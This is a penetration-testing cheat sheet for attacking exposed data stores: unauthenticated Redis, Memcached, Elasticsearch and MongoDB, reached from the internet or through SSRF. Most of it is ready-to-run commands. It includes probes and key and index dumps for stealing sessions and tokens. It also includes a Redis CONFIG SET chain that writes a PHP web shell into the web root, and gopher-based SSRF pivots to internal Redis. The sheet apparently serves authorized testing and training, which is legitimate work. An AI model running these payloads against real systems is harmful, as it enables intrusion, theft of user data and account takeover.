# Insecure Cache / Data Store Exposure

> Unauthenticated Redis, Memcached, Elasticsearch, MongoDB, CouchDB, RabbitMQ exposed to the internet or reachable via SSRF — leading to session hijack, cache poisoning, data theft, or RCE (Redis Lua/EVAL, master-replica).

## Summary

* [Tools](#tools)
* [Methodology](#methodology)
    * [Confirm Exposure](#confirm-exposure)
    * [Determine Auth State](#determine-auth-state)
    * [Map the Data](#map-the-data)
    * [Extract High-Value Keys](#extract-high-value-keys)
    * [Escalate to Write/RCE](#escalate-to-write-rce)
    * [Chain Through the App](#chain-through-the-app)
* [Payloads](#payloads)
* [Labs](#labs)
* [References](#references)

## Tools

* [redis-cli](https://redis.io/docs/latest/develop/connect/cli/) - Redis probing, data access, CONFIG/RCE chains
* [netcat (nc)](https://nmap.org/ncat/) - Raw protocol probes
* [nmap](https://nmap.org) - `--script mongodb-info`, port discovery
* [mongosh](https://www.mongodb.com/docs/mongodb-shell/) - MongoDB unauthenticated access
* [Shodan](https://www.shodan.io) - Internet exposure discovery

## Methodology

### Confirm Exposure

Reach the store from the internet or via SSRF:

```bash
# Redis
echo -e "PING" | nc -w3 <ip> 6379     # +PONG = unauthenticated
# Memcached
printf 'stats\r\n' | nc -w3 <ip> 11211
# Elasticsearch
curl -s <ip>:9200/_cat/indices?v
# MongoDB
nmap --script mongodb-info -p 27017 <ip>
```

### Determine Auth State

Try the default/empty credential; check `requirepass` (Redis), ES security (401), Mongo no-auth. If auth is on, note the version and hunt for leaked config; otherwise you have full access.

### Map the Data

* Redis: `KEYS *`, `INFO`, `CONFIG GET *` — look for `session:*`, `token:*`, `user:*`
* ES: `/_cat/indices`, then `/_search?size=1` per index — look for logs, users, tokens
* Memcached: `stats items`, `stats cachedump <slab> 0`, `get <key>`

### Extract High-Value Keys

Session IDs (`session:*`), OAuth tokens, reset tokens, JWTs. If the app reads sessions from Redis, a stolen session key = full ATO.

### Escalate to Write/RCE

* **Redis:** `EVAL`/Lua for script execution; on vulnerable versions `CONFIG SET dir/dbfilename` + cron/ssh-key/webshell write → RCE. Even without RCE, `SET` a poisoned cache value.
* **Memcached:** overwrite cached responses (cache poisoning → phishing/XSS).
* **ES:** data theft usually enough; check writable scripts on old versions.

### Chain Through the App

Hijack a live session, poison a cached page, or extract user PII for the report.

## Payloads

```bash
# Redis unauthenticated probe + data pull
echo -e "INFO\r\nKEYS *\r\n" | nc -w3 <ip> 6379

# Redis CONFIG / write path (RCE chain on vulnerable versions)
redis-cli -h <ip> CONFIG SET dir /var/www/html
redis-cli -h <ip> CONFIG SET dbfilename shell.php
redis-cli -h <ip> SET shell '<?php system($_GET["c"]);?>'
redis-cli -h <ip> SAVE

# Memcached stats + enumerate keys
printf 'stats\r\nstats items\r\n' | nc -w3 <ip> 11211

# Elasticsearch — find and dump indices
curl -s http://<ip>:9200/_cat/indices?v
curl -s http://<ip>:9200/users/_search?size=5

# MongoDB unauthenticated
mongosh --host <ip> --port 27017 --eval 'db.adminCommand({listDatabases:1})'
```

```bash
# SSRF pivot: reach the store through the app's SSRF
curl -s "https://target.com/fetch?url=http://<internal-ip>:9200/_cat/indices"
curl -s "https://target.com/fetch?url=gopher://<internal-ip>:6379/_INFO%0d%0a"   # gopher to Redis
```

## Labs

* [HackTheBox - Machines (Redis/MongoDB exposure)](https://www.hackthebox.com)
* [TryHackMe - Redis exploitation rooms](https://tryhackme.com)

## References

* [Redis - Security](https://redis.io/docs/latest/operate/oss_and_stack/management/security/)
* [Gopherus - SSRF to Redis](https://github.com/tarunkant/Gopherus)
* [Redis RCE - various write-ups](https://www.agarri.fr/blog/archives/2014/09/11/trying_to_hack_redis_via_http_requests/index.html)
